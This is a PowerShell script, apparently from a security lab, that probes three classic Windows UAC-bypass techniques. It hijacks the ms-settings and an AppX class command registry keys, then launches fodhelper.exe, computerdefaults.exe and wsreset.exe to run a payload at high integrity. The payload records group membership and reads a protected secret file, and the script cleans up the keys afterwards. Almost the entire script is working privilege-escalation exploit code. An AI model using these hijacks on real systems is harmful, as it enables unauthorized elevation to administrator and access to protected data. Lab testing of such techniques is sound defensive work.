# VSCT Lab — medium-context probe run INSIDE the interactive session (session 2,
# WinSta0) via: interactive task (Administrator) -> Start-Process -Credential labadmin.
# Tests the classic UAC-bypass vehicles with their documented handler hijacks and
# records whether a high-integrity payload proof was produced for each.
$ErrorActionPreference = 'Continue'
$out = 'C:\Users\labadmin\interactive-probe.txt'
$pay = 'C:\Users\labadmin\vsct-payload.cmd'
$hproof = 'C:\Users\labadmin\vsct-payload-proof.txt'
$keyMS = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
$keyAppX = 'HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command'
Remove-Item $out, $hproof -ErrorAction SilentlyContinue

'== medium interactive probe start' | Out-File $out -Encoding ascii
(whoami /groups | Select-String 'Mandatory Label').Line | Out-File $out -Append -Encoding ascii
'session: ' + (Get-Process -Id $PID).SessionId | Out-File $out -Append -Encoding ascii
'userInteractive: ' + [Environment]::UserInteractive | Out-File $out -Append -Encoding ascii

$cmdPay = @'
whoami /groups > C:\Users\labadmin\vsct-payload-proof.txt
type C:\vsct\protected\secret.txt >> C:\Users\labadmin\vsct-payload-proof.txt
'@
Set-Content -Path $pay -Value $cmdPay -Encoding ASCII

function Reset-Keys {
  Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item -Path 'HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2' -Recurse -Force -ErrorAction SilentlyContinue
}

function Probe([string]$name, [string]$key, [string]$exe) {
  ('---- candidate: ' + $name) | Out-File $out -Append -Encoding ascii
  Reset-Keys
  Remove-Item $hproof -ErrorAction SilentlyContinue
  if ($key) {
    New-Item -Path $key -Force | Out-Null
    Set-ItemProperty -Path $key -Name '(Default)' -Value $pay
    New-ItemProperty -Path $key -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
  }
  try {
    Start-Process -FilePath $exe
  } catch {
    ('   launch ERR: ' + $_.Exception.Message) | Out-File $out -Append -Encoding ascii
    return
  }
  Start-Sleep -Seconds 10
  $ok = Test-Path $hproof
  ('   proof: ' + $ok) | Out-File $out -Append -Encoding ascii
  if ($ok) {
    ((Get-Content $hproof | Select-String 'Mandatory Label').Line.Trim()) | Out-File $out -Append -Encoding ascii
    ((Get-Content $hproof | Select-String 'Administrators').Line -join ' ; ') | Out-File $out -Append -Encoding ascii
    ((Get-Content $hproof | Select-String 'SECRET-').Line -join ' ; ') | Out-File $out -Append -Encoding ascii
  }
}

Probe 'c0 fodhelper + ms-settings' $keyMS 'C:\Windows\System32\fodhelper.exe'
Probe 'c1 computerdefaults + ms-settings' $keyMS 'C:\Windows\System32\computerdefaults.exe'
Probe 'c2 wsreset + AppX key' $keyAppX 'C:\Windows\System32\wsreset.exe'

'---- cleanup' | Out-File $out -Append -Encoding ascii
Reset-Keys
Get-Process fodhelper, computerdefaults, wsreset -ErrorAction SilentlyContinue | Stop-Process -Force
'== probe done' | Out-File $out -Append -Encoding ascii
